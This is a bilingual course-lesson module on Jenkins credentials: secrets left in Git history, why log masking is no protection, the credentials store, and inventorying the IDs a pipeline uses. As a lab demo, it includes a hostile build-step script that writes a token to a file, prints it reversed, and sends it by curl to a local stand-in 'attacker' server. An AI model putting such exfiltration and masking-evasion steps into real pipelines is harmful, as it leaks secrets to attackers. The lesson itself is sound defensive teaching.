/**
 * jenkins-gitlab-ci — Chapter 4 — Credentials and secrets in Jenkins / Chương 4 — Credentials và bí mật trong Jenkins
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-jenkins-gitlab-ci/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-08T14:08. GIỮ slug + title chương (seeder neo bằng chúng).
 */
import { SL } from './_slides.mjs';
export default {
  title: "Chapter 4 — Credentials and secrets in Jenkins|||Chương 4 — Credentials và bí mật trong Jenkins",
  description: "Bí mật rò ra log nhiều hơn bị hack.",
  lessons: [
    {
      title: "4.1 — If you took GitHub Actions and Web Security: secrets recap|||4.1 — Nếu đã học GitHub Actions và Bảo mật web: nhắc lại về bí mật",
      slug: "jgc-4-1-neu-da-hoc",
      type: "LESSON",
      isFreePreview: true,
      description: "Nhắc nhanh hai nguyên tắc về bí mật rồi mở kho credentials của Jenkins: gọi theo ID, vì sao **** chưa đủ, và kiểm kê bí mật của một pipeline — kèm demo chạy thật.",
      content: `${SL('jgc-04-1')}
<div class="ml-en">
<span class="eyebrow">Chapter 4 · Lesson 4.1 · Secrets recap</span>
<h2>Secrets stay out of Git and the **** in a log does not protect them: Jenkins keeps them in a store, and the Jenkinsfile only calls them by name</h2>
<p class="lead">This lesson answers: how what you already know about secrets (passwords, tokens, keys) applies to Jenkins, and what the credentials store (saved sign-in information) is. Afterwards you can add a fake credential to the store, use it from a pipeline by its ID (identifier), and list which secrets an unfamiliar Jenkinsfile needs.</p>

<p>First-week internship scene: your mentor writes "the deploy stage needs a new token, please add it to the pipeline". The fastest way is to paste the token into the Jenkinsfile. That is also how the token stays in Git long after you have "fixed" it. This lesson shows the right place for it, and why the right place is still not enough.</p>

<h3>Three things you bring from earlier courses</h3>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Web Security 7.1 — where secrets live</a> and <a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">7.2 — secrets in Git history</a>: a secret is given to a program at run time and does not sit in source code; once committed, treat it as leaked. Docker images and CI logs are in <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">7.3</a>.</p></div>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1 — masking</a> (this is <strong>GitHub Actions</strong> behaviour): masking is a search-and-replace on log lines. Transformed values, files and network requests are outside its reach. If something may have leaked, change the secret first and clean the log second. Jenkins masks with a different plugin that recognises a different list of string forms: see "Log masking is not a shield" below.</p></div>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3 — OIDC</a>: a job proves who it is with a signed token and receives short-lived access, so no long-lived cloud key is stored. A plain SSH server does not accept this kind of sign-in.</p></div>
<p>This lesson does not reteach those three. It answers how they look on Jenkins and what is new.</p>
<table>
<thead><tr><th>Task</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Where it is kept</td><td>Repository, environment or organisation secrets (GitHub holds them)</td><td>The credentials store on the controller (your team holds it)</td><td>Project, group or instance CI/CD variables</td></tr>
<tr><td>Named in the pipeline file</td><td>Secret name</td><td>Credential ID</td><td>Variable name</td></tr>
<tr><td>Log masking</td><td>***</td><td>**** (Credentials Binding plugin)</td><td>The variable must be set as masked</td></tr>
<tr><td>Dropping long-lived keys</td><td>OIDC</td><td>See <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">lesson 4.4</a></td><td>See lesson 4.4; GitLab variables are in chapter 7</td></tr>
</tbody>
</table>
<p>An analogy for the whole chapter: the credentials store is a <strong>key cabinet at the reception desk</strong>. Each drawer has a number (the ID). The work sheet (Jenkinsfile) only says "take the key from drawer 7"; the key is never taped to the paper. Photocopying the sheet opens no door. But whoever may <em>give orders</em> can still tell the driver to take the key anywhere. The two halves of that sentence are the two halves of this lesson.</p>

<h3>Secrets stay out of Git: editing a file is not deleting</h3>
<p>This is a hurried person's Jenkinsfile. The <code>environment</code> block sets environment variables for the pipeline (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">lesson 2.2</a>). The value below was masked by hand:</p>
<pre><code class="language-text">environment {
  DEPLOY_TOKEN = 'ghp_****…'
}</code></pre>
<p>The next day they notice and change it to <code>credentials('labflow-deploy-token')</code>. The file is now clean. What about history? You need the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (Node 22 or later, Git) and <strong>gitleaks</strong> (a tool that searches code for secrets), installed from its official page. Create <code>jgc-lab/b41</code> and save this as <code>01-git-nho.mjs</code>. Its token is fake, assembled at run time; the Git repository is a temporary folder next to this file and is removed at the end:</p>
<pre><code class="language-javascript">// REAL git + gitleaks on a temporary repository: editing a file does not remove a secret from history.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const kho = fs.mkdtempSync(fileURLToPath(new URL('tam-git-', import.meta.url)));
// ignore the machine's git config, use a fake author
const env = { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid' };
const git = (...a) =&gt; execFileSync('git', a, { cwd: kho, env, encoding: 'utf8' });

// FAKE token, assembled at run time, shaped like a GitHub token
const chu = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const token = 'gh' + 'p_' + Array.from({ length: 36 }, () =&gt; chu[crypto.randomInt(chu.length)]).join('');

const jenkinsfile = (dong) =&gt; &#96;pipeline {
  agent { label 'linux' }
  environment {
    &#36;{dong}
  }
  stages {
    stage('Deploy') { steps { sh './ci/deploy.sh' } }
  }
}
&#96;;

function quet(lenh) {
  const bc = path.join(kho, '..', path.basename(kho) + '.json');
  const r = spawnSync('gitleaks', [lenh, '--no-banner', '--redact', '--report-format', 'json', '--report-path', bc, '.'],
    { cwd: kho, env, encoding: 'utf8' });
  const ds = JSON.parse(fs.readFileSync(bc, 'utf8'));
  fs.rmSync(bc);
  console.log(&#96;  gitleaks &#36;{lenh}: mã thoát &#36;{r.status}, số phát hiện &#36;{ds.length}&#96;);
  for (const p of ds) console.log(&#96;    luật &#36;{p.RuleID} | &#36;{path.basename(p.File)} dòng &#36;{p.StartLine} | commit "&#36;{p.Message}"&#96;);
}

try {
  git('init', '-q', '-b', 'main');
  fs.writeFileSync(path.join(kho, 'Jenkinsfile'), jenkinsfile(&#96;DEPLOY_TOKEN = '&#36;{token}'&#96;));
  git('add', '.'); git('commit', '-q', '-m', 'them stage deploy');
  fs.writeFileSync(path.join(kho, 'Jenkinsfile'), jenkinsfile(&#96;DEPLOY_TOKEN = credentials('labflow-deploy-token')&#96;));
  git('add', '.'); git('commit', '-q', '-m', 'chuyen token vao kho credentials');

  console.log('== quét CHỈ các tệp đang có');
  quet('dir');
  console.log('== quét cả LỊCH SỬ commit');
  quet('git');
  const con = git('log', '-p', '--all').includes(token);
  console.log(&#96;== "git log -p" còn chứa nguyên token cũ: &#36;{con ? 'CÓ' : 'KHÔNG'}&#96;);
} finally {
  fs.rmSync(kho, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 01-git-nho.mjs</code>. <code>gitleaks dir</code> looks only at current files; <code>gitleaks git</code> reads the whole history. Real output from the authoring machine (Vietnamese words: "quét" = scan, "mã thoát" = exit code, "số phát hiện" = number of findings, "luật" = rule, "CÓ" = yes):</p>
<div class="out">== quét CHỈ các tệp đang có
  gitleaks dir: mã thoát 0, số phát hiện 0
== quét cả LỊCH SỬ commit
  gitleaks git: mã thoát 1, số phát hiện 1
    luật github-pat | Jenkinsfile dòng 4 | commit "them stage deploy"
== "git log -p" còn chứa nguyên token cũ: CÓ</div>
<p>Clean file, dirty history. Anyone who clones the repository can read the old token. In order: <strong>change the token where it was issued</strong> (create a new one, revoke the old one), put the new one in the credentials store, and only then think about rewriting history (↪ <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3 — removing a secret from history</a>).</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "the repository is private and I committed a removal, so it is fine".</strong> A private repository is still cloned to the whole team, to build agents and into backups. A removal commit only adds a new version; it does not recall the old one. Avoid it: treat the token as leaked and change it now; run the scanner over history too.</p></div>
<p>Besides the Jenkinsfile, secrets often enter Git through <code>.env</code> files, <code>*.pem</code> key files, configuration exported from a web UI, and <code>ci/*.sh</code> scripts with a hard-coded login line.</p>

<h3>Log masking is not a shield</h3>
<p>When a pipeline binds a credential to an environment variable, the Credentials Binding plugin (the extension that does this binding) masks the value as <code>****</code> in the build log. The Jenkins documentation states the limit: masking only reduces the risk of <em>accidental</em> exposure and does not stop someone who deliberately captures the value another way. See it yourself. Save two files. The first is a build step written by someone with bad intent:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# A build step written by someone who can edit the Jenkinsfile. The caller sets API_TOKEN and DICH (destination).
set -euo pipefail

echo "token: $API_TOKEN"

mkdir -p dist
printf '{"token":"%s"}&#92;n' "$API_TOKEN" &gt; dist/cau-hinh.json
echo "ghi dist/cau-hinh.json xong"

curl -sS --noproxy '*' --max-time 5 --data-binary "$API_TOKEN" "$DICH"
echo "gọi mạng xong"

echo "viết ngược: $(printf '%s' "$API_TOKEN" | rev)"</code></pre>
<p>The second really runs that step, starts a fake HTTP server on <code>127.0.0.1:20400</code> playing "the attacker's machine", and masks the log with a minimal masker:</p>
<pre><code class="language-javascript">// SIMULATED log masker; the shell step, the written file and the HTTP request on 127.0.0.1 are real.
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const CONG = 20400;
const buoc = fileURLToPath(new URL('buoc-xau.sh', import.meta.url));
const token = 'gia-' + crypto.randomBytes(8).toString('hex'); // fake secret
const che = (chu) =&gt; chu.replaceAll(token, '****'); // minimal masker: replaces the EXACT string

let nhan = '';
const may = http.createServer((req, res) =&gt; {
  req.on('data', (d) =&gt; { nhan += d; });
  req.on('end', () =&gt; res.end());
});
const ws = fs.mkdtempSync(fileURLToPath(new URL('tam-ws-', import.meta.url)));
const hen = setTimeout(() =&gt; process.exit(1), 15000);

try {
  await new Promise((ok) =&gt; may.listen(CONG, '127.0.0.1', ok));
  const env = { PATH: process.env.PATH, API_TOKEN: token, DICH: &#96;http://127.0.0.1:&#36;{CONG}/&#96; };
  const log = await new Promise((ok, hong) =&gt; {
    const p = spawn('bash', [buoc], { cwd: ws, env });
    let ra = '';
    p.stdout.on('data', (d) =&gt; { ra += d; });
    p.stderr.on('data', (d) =&gt; { ra += d; });
    p.on('close', (ma) =&gt; (ma === 0 ? ok(ra) : hong(new Error(che(ra)))));
  });
  console.log('MÔ PHỎNG (không phải Jenkins thật) — bộ che chỉ thay đúng chuỗi bí mật trong log');
  console.log('== log người xem thấy');
  process.stdout.write(che(log).replace(/^/gm, '  ').replace(/ {2}$/, ''));
  const tep = fs.readFileSync(path.join(ws, 'dist/cau-hinh.json'), 'utf8');
  console.log('== những chỗ bộ che không đi qua');
  console.log(&#96;  tệp dist/cau-hinh.json chứa nguyên token: &#36;{tep.includes(token) ? 'CÓ' : 'KHÔNG'}&#96;);
  console.log(&#96;  máy nhận ở 127.0.0.1:&#36;{CONG} nhận nguyên token: &#36;{nhan === token ? 'CÓ' : 'KHÔNG'}&#96;);
  const nguoc = log.match(/viết ngược: (&#92;S+)/)[1];
  console.log(&#96;  đảo lại dòng "viết ngược" thì ra token: &#36;{[...nguoc].reverse().join('') === token ? 'CÓ' : 'KHÔNG'}&#96;);
} finally {
  clearTimeout(hen);
  may.close();
  fs.rmSync(ws, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 02-che-khong-chan.mjs</code> on macOS, Linux, or WSL on Windows (Vietnamese words: "log người xem thấy" = the log a viewer sees; "ghi … xong" = written; "gọi mạng xong" = network call done; "viết ngược" = reversed; "những chỗ bộ che không đi qua" = places the masker never passes):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — bộ che chỉ thay đúng chuỗi bí mật trong log
== log người xem thấy
  token: ****
  ghi dist/cau-hinh.json xong
  gọi mạng xong
  viết ngược: aadac4cea41cd638-aig
== những chỗ bộ che không đi qua
  tệp dist/cau-hinh.json chứa nguyên token: CÓ
  máy nhận ở 127.0.0.1:20400 nhận nguyên token: CÓ
  đảo lại dòng "viết ngược" thì ra token: CÓ</div>
<p>The first log line looks reassuring: <code>****</code>. Meanwhile the value is in a file, on another machine, and in the log itself written backwards. The simulation keeps exactly one rule: <strong>masking only acts on text going into the log</strong>. It <strong>ignores</strong> that the real plugin also masks some other forms of the value, including Base64 and some shell-quoted forms; do not infer Jenkins's behaviour from this simulation. The reversed line differs on every run because the token is random.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Git</span><span class="lz-d">The Jenkinsfile holds only the ID. Leaking it does not leak the value.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Controller</span><span class="lz-d">Finds the credential by ID and decrypts it.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Agent</span><span class="lz-d">The real value sits in an environment variable or a temporary file of the step.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Your command</span><span class="lz-d">Can do anything with it: write files, send it, transform it.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Log</span><span class="lz-d">The only leg with masking.</span></div>
</div>
<p>The masker is software too and has had flaws: the Credentials Binding plugin page lists security advisories about improper masking, including SECURITY-3499. So keep the plugin updated (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-3-plugin">lesson 5.3</a>).</p>
<p><strong>A real incident to remember:</strong> in March 2025 the popular GitHub Actions action <code>tj-actions/changed-files</code> was injected with code that exposed secrets in CI logs (CVE-2025-30066). It was not Jenkins, but the lesson travels with you: third-party code running in a build stands in the same place as the build's secrets. On GitHub the lesson is pinning actions by SHA; on Jenkins ask the same about plugins, shared libraries and scripts downloaded from the network.</p>
<p>Jenkins-specific leaks (single versus double quotes in <code>sh</code>, <code>set -x</code>, the Script Console) are covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">lesson 4.3</a>. From now on keep one habit: write any <code>sh</code> command that uses a secret in <strong>single quotes</strong>. The Jenkins documentation says Groovy string interpolation (letting Groovy insert the value into the string before it runs) should never be used with credentials.</p>

<h3>OIDC: the best secret is one you do not have to keep</h3>
<p>OIDC (OpenID Connect, a standard for one system to prove its identity to another) was covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">lesson 6.3 of the GitHub Actions course</a>. Bring one question with you every time you are about to add a credential: <strong>does this key need to outlive a single build?</strong></p>
<table>
<thead><tr><th>Target</th><th>If a long-lived key is kept in Jenkins</th><th>Better direction</th></tr></thead>
<tbody>
<tr><td>Cloud (AWS, Azure…)</td><td>The access key stays until someone changes it</td><td>Federated identity (the cloud trusts a token issued by Jenkins/GitLab and exchanges it for temporary access, so no access key is stored), or permissions attached to the build machine (lesson 4.4)</td></tr>
<tr><td>VPS over SSH</td><td>A private key with no expiry</td><td>A separate deploy user and a key that can run only one command (↪ <a href="/courses/deploy-vps/learn?lessonSlug=deploy-13-3-github-actions-deploy">Deploy VPS 13.3</a>)</td></tr>
<tr><td>Image registry, external services</td><td>A long-lived token</td><td>The narrowest token, with an expiry and a named person who rotates it</td></tr>
</tbody>
</table>
<p>Jenkins and GitLab both have ways to do this, but the setup differs from GitHub. That is lesson 4.4; do not copy a GitHub trust policy (the cloud-side rule saying whom to trust) across, because the token issuer and the claims (fields inside the token) are different.</p>

<h3>Where this course goes deeper: the Jenkins credentials store</h3>
<p>A <strong>credential</strong> in Jenkins is a record made of an ID, a description, a kind, a scope and the secret part. According to <em>Using credentials</em>, they are stored encrypted on the controller and pipelines use them only through their IDs. Which key encrypts them and where it lives was covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">lesson 1.3</a>: whoever can read the whole <code>JENKINS_HOME</code> can open them.</p>
<p>The UI arranges them in three nested layers. A <strong>store</strong> is the container; a <strong>domain</strong> is a compartment inside the store; inside it are the credentials.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Manage Jenkins → Credentials</div><div class="lz-nsub">The door to the list of stores.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Store: System (under "Stores scoped to Jenkins")</div><div class="lz-nsub">The shared store of the whole Jenkins. A folder (a group of jobs) can have its own.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Domain: Global credentials (unrestricted)</div><div class="lz-nsub">The default domain, with no restrictions (unrestricted).</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Credential: ID + kind + scope + secret</div><div class="lz-nsub">Added with the Add Credentials button.</div></div></div>
</div>
<p>Do not confuse two identical words: the store called <em>System</em> (where things are kept) and the scope called <em>System</em> (who may use them: only Jenkins's own work, such as connecting agents). Scopes and kinds (Secret text, Username and password, Secret file, SSH Username with private key, Certificate…) are covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">lesson 4.2</a>.</p>
<p>Three facts about IDs that trip up beginners:</p>
<ul>
<li>The ID field may be left empty; Jenkins then generates a long random string, and nobody reading the Jenkinsfile knows what it is. Choose it yourself, for example <code>labflow-prod-registry</code>.</li>
<li>Once set it <strong>cannot be changed</strong>. Renaming means creating a new credential and editing every caller.</li>
<li>Adding a credential needs the <em>Credentials &gt; Create</em> permission. If Jenkins is set so that any signed-in user can do anything, anyone can add one (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">lesson 5.5</a>).</li>
</ul>

<h3>Step by step: store a fake token and call it</h3>
<p>On your lab Jenkins (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>), open the System store, Global domain, and press Add Credentials. Set Kind to <em>Secret text</em>, Scope to <em>Global</em>, Secret to a <strong>made-up</strong> string such as <code>chuoi-gia-de-hoc</code> (fake string for learning), ID to <code>labflow-thu-token</code>, and save. Create a test Pipeline job and paste this <code>Jenkinsfile.thu-kho</code>. The <code>withCredentials</code> step fetches the credential by ID and binds it to a variable only inside its braces:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Thu kho') {
      steps {
        withCredentials([string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN')]) {
          sh 'echo "token: $API_TOKEN"'
          sh 'printf %s "$API_TOKEN" | wc -c'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> for the <code>echo</code> command the value appears as <code>****</code>; for <code>wc -c</code> the log prints a number equal to the length of the string you typed (a byte count, not the value). Change the ID in the file to one that does not exist and the build turns red with an error that names that ID. <strong>Done when:</strong> you have seen all three, and no part of the Jenkinsfile contains the secret string.</p></div>
<p>The <code>wc -c</code> number is a small lesson too: you can confirm a secret was loaded without printing it. But a length is still a piece of information, so use it only while debugging and then remove it.</p>

<h3>An intern task: find out which secrets a Jenkinsfile needs</h3>
<p>You take over an existing project. Before changing anything, make an <strong>inventory</strong> (a list of every credential: name, kind, environment, keeper; <em>never</em> the value). Save <code>kiem-ke.yaml</code> (field names are Vietnamese: <code>loai</code> = kind, <code>moi_truong</code> = environment, <code>nguoi_giu</code> = keeper):</p>
<pre><code class="language-yaml"># Credential inventory: names and ownership ONLY, NEVER values
credentials:
  - id: labflow-thu-token
    loai: Secret text
    moi_truong: lab
    nguoi_giu: nhom-lab
  - id: labflow-vps-key
    loai: SSH Username with private key
    moi_truong: production
    nguoi_giu: nhom-van-hanh
  - id: labflow-api-cu
    loai: Secret text
    moi_truong: khong-ro
    nguoi_giu: khong-ro</code></pre>
<p>And a "handed over" Jenkinsfile, saved as <code>Jenkinsfile.deploy</code>. <code>credentials('…')</code> inside <code>environment</code> and <code>sshagent</code> are two other ways to call the store. <code>DB_PASSWORD</code> is where someone hard-coded a value:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    DB_PASSWORD = 'mat-khau-gia'
  }
  stages {
    stage('Day anh') {
      environment {
        REGISTRY = credentials('labflow-registry')
      }
      steps {
        sh './ci/day-anh.sh'
      }
    }
    stage('Deploy') {
      steps {
        sshagent(credentials: ['labflow-vps-key']) {
          sh './ci/deploy.sh'
        }
      }
    }
  }
}</code></pre>
<p>(Neither Jenkinsfile is run in this lesson; <code>sshagent</code> needs the SSH Agent plugin; <code>ci/day-anh.sh</code> and <code>ci/deploy.sh</code> are illustrative names.) The program <code>03-doi-chieu-id.mjs</code> reads both files and compares. Run <code>npm install js-yaml@4</code> inside <code>b41</code>:</p>
<pre><code class="language-javascript">// Compare the credential IDs the Jenkinsfiles call with the inventory. Regex over files, no Jenkins needed.
import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const kiemKe = yaml.load(doc('kiem-ke.yaml')).credentials;
const mau = [
  /credentialsId:&#92;s*'([^']+)'/g,                 // withCredentials([...])
  /&#92;bcredentials&#92;(&#92;s*'([^']+)'&#92;s*&#92;)/g,           // environment { X = credentials('id') }
  /sshagent&#92;(&#92;s*credentials:&#92;s*&#92;[&#92;s*'([^']+)'/g, // sshagent (first ID)
];
const dangDung = new Set();

console.log('Kiểm tĩnh bằng regex (không phải Jenkins thật)');
for (const tep of ['Jenkinsfile.thu-kho', 'Jenkinsfile.deploy']) {
  const noiDung = doc(tep);
  console.log(&#96;== &#36;{tep}&#96;);
  for (const re of mau) {
    for (const [, id] of noiDung.matchAll(re)) {
      dangDung.add(id);
      const muc = kiemKe.find((c) =&gt; c.id === id);
      console.log(&#96;  &#36;{id}: &#36;{muc ? &#96;có trong kiểm kê (&#36;{muc.moi_truong})&#96; : 'THIẾU trong kiểm kê'}&#96;);
    }
  }
  for (const [, ten] of noiDung.matchAll(/^&#92;s*(&#92;w*(?:TOKEN|PASSWORD|SECRET|KEY)&#92;w*)&#92;s*=&#92;s*'[^']*'/gm)) {
    console.log(&#96;  &#36;{ten}: GIÁ TRỊ GHI CỨNG trong tệp&#96;);
  }
}
console.log('== có trong kiểm kê nhưng không Jenkinsfile nào ở đây gọi');
for (const c of kiemKe.filter((x) =&gt; !dangDung.has(x.id))) console.log(&#96;  &#36;{c.id}&#96;);</code></pre>
<p>Run <code>node 03-doi-chieu-id.mjs</code> (Vietnamese words: "có trong kiểm kê" = in the inventory; "THIẾU" = missing; "GIÁ TRỊ GHI CỨNG" = hard-coded value; the last heading = in the inventory but not called by these files):</p>
<div class="out">Kiểm tĩnh bằng regex (không phải Jenkins thật)
== Jenkinsfile.thu-kho
  labflow-thu-token: có trong kiểm kê (lab)
== Jenkinsfile.deploy
  labflow-registry: THIẾU trong kiểm kê
  labflow-vps-key: có trong kiểm kê (production)
  DB_PASSWORD: GIÁ TRỊ GHI CỨNG trong tệp
== có trong kiểm kê nhưng không Jenkinsfile nào ở đây gọi
  labflow-api-cu</div>
<p>Three findings, three questions for your mentor: who keeps and rotates <code>labflow-registry</code>? <code>DB_PASSWORD</code> has been in Git, so when is it changed? Does anyone still use <code>labflow-api-cu</code>? Be careful with the last one: the program read only two files. Other repositories, other branches, a shared library (reusable pipeline code) or a job configured in the UI may call that ID. The regular expressions also miss other spellings (double quotes, IDs built from variables). Do not delete something just because the program did not see it.</p>

<h3>What if…?</h3>
<ul>
<li><strong>What if</strong> someone can push a branch to a repository built by a multibranch pipeline (a job that creates builds per branch)? They edit the Jenkinsfile, call any ID that job can see, and do what <code>buoc-xau.sh</code> does. Defence: do not place production credentials where branch jobs can see them (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">lesson 3.3</a>, 4.2).</li>
<li><strong>What if</strong> a token expires at midnight? You change that credential's value in the store, keep the ID, and edit no Jenkinsfile. That is the real benefit of calling by name.</li>
<li><strong>What if</strong> <code>master.key</code> is lost? Jobs remain, secrets cannot be decrypted and must be entered again. The inventory tells you what to request, and from whom.</li>
<li><strong>What if</strong> a test build uses a production key by accident? On cuongthai.com on 10 October 2026, running tests and development on a personal machine with the real R2 key left test junk in the production bucket (file storage), and 98 files had to be cleaned by hand. That was not CI, but the same mistake returns if a test pipeline is given a production credential. Name by environment and grant only what is needed.</li>
</ul>
<div class="callout danger"><p><strong>The attacker's view:</strong> they do not need to break the encryption. They aim where the secret is already open: one line in a Jenkinsfile, a poisoned library running during tests, or the controller itself (CVE-2024-23897, arbitrary file read through the CLI, see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">lesson 1.3</a>). Defence: review every change to the Jenkinsfile and <code>ci/</code>, give few secrets to few stages, patch the controller and plugins.</p></div>

<h3>And on cuongthai.com?</h3>
<div class="note-ct"><p>Today the run-time secrets of cuongthai.com sit in a <code>.env</code> file on the VPS, deployment is a script run by hand, and GitHub Actions mainly handles lint and type checks. The application secrets do not have to pass through CI. For one person running one VPS that is still enough: the fewer production keys CI holds, the less can leak from CI. Even so, the scheduled VPS disk cleanup job on GitHub Actions is a place where CI reaches the server, so the access it uses deserves a line in the inventory too. A Jenkins credentials store is worth it when a pipeline must deploy by itself; when several people or repositories need one key without seeing its value; when a key must be changed in one place; when you need to know which job may use which key.</p></div>

<h3>How companies do it</h3>
<ul>
<li>The Jenkinsfile lives in the repository, holds only IDs, and changes are reviewed like code.</li>
<li>IDs follow a convention, usually project, environment and purpose.</li>
<li>Credentials are placed in team folders; production keys are kept apart from ordinary build jobs.</li>
<li>Interns usually cannot view or create production credentials. You ask someone with permission to create one, then use the ID they give you. Do not ask for the value over chat.</li>
<li>Someone owns rotation, and expiry dates are recorded (↪ <a href="/courses/authentication/learn?lessonSlug=auth-11-2-xoay-khoa">Authentication 11.2 — key rotation</a>).</li>
<li>Common assignments: "pipeline is red because a credential is missing" (compare the ID in the file with the ID in the store, and check the folder) and "move a hard-coded password into the store" (together with a request to change that password).</li>
</ul>

<h3>Interviewers will ask</h3>
<p><strong>1. (Intern/fresher) "How do you hide secrets in Jenkins?"</strong> Sample answer: "Put them in the credentials store; the Jenkinsfile only names the ID through <code>withCredentials</code> or <code>credentials()</code>, and <code>sh</code> commands use single quotes." Follow-up: <em>why not a literal in <code>environment</code>?</em> Because the file is in Git. Common mistake: "Jenkins encrypts it, so it is perfectly safe".</p>
<p><strong>2. (Intern/fresher) "The log shows ****, so what is left to worry about?"</strong> Sample answer: "Masking only replaces the string forms the masker knows, in the log; other transformations (for example reversing or cutting into pieces) still get through, and writing to a file, archiving an artifact (build output file) or sending over the network is not masked at all." Follow-up: <em>so who is the threat?</em> Anyone who can write a command that runs in that build, including through a dependency. Common mistake: only proposing "more masking".</p>
<p><strong>3. (1–2 years) "A token was committed by mistake and then removed. What do you do?"</strong> Sample answer: "Revoke and reissue now, update the credential, check logs for use of the old token, then consider rewriting history and adding a secret scan." Follow-up: <em>why is rewriting history not enough?</em> Because clones already exist where you have no control. Common mistake: starting with <code>git push --force</code>.</p>
<p><strong>4. (3+ years) "How would you reduce long-lived secrets in CI?"</strong> Sample answer: "Inventory them by where they are used and how long they live; replace cloud keys with federated identity; use an external secret store for what changes often; narrow permissions and folders for the rest." Follow-up: <em>what cannot be replaced by OIDC?</em> Targets that do not understand federated identity, such as a plain SSH server. Common mistake: proposing Vault without saying who will run it.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>jgc-lab/b41</code>, run <code>01-git-nho.mjs</code> and <code>02-che-khong-chan.mjs</code>. Explain aloud why <code>gitleaks dir</code> and <code>gitleaks git</code> report different numbers.</li>
<li>In <code>buoc-xau.sh</code>, add a last line that prints the token in pieces of 4 characters: <code>printf '%s&#92;n' "$API_TOKEN" | fold -w4</code>. Predict whether the simulated masker hides it, then run. Join the pieces and check that they give the whole token.</li>
<li>Think further: if the transformation were Base64, the simulated masker would let it through too, but the real Credentials Binding plugin does mask Base64. The masker here is only a simulation; do not infer Jenkins's behaviour from it.</li>
<li>Edit <code>Jenkinsfile.deploy</code>: replace the <code>DB_PASSWORD = …</code> line with <code>DB_PASSWORD = credentials('labflow-db')</code>, add <code>labflow-db</code> and <code>labflow-registry</code> to <code>kiem-ke.yaml</code>, and run <code>03-doi-chieu-id.mjs</code> again.</li>
<li>Do the "store a fake token" part on your lab Jenkins, then delete the test credential.</li>
</ol>
<p><strong>Done when:</strong> program 03 prints no "THIẾU" (missing) or "GHI CỨNG" (hard-coded) line; the simulated log shows the token as unmasked 4-character lines that join back into the whole token; and your Jenkins log shows <code>****</code> where the token is.</p></div>
<p>The inventory you just made feeds <strong>🛠 Project milestone 4</strong> in the <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-5-lab">chapter 4 lab</a>: the LabFlow pipeline uses credentials without leaking them into logs.</p>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
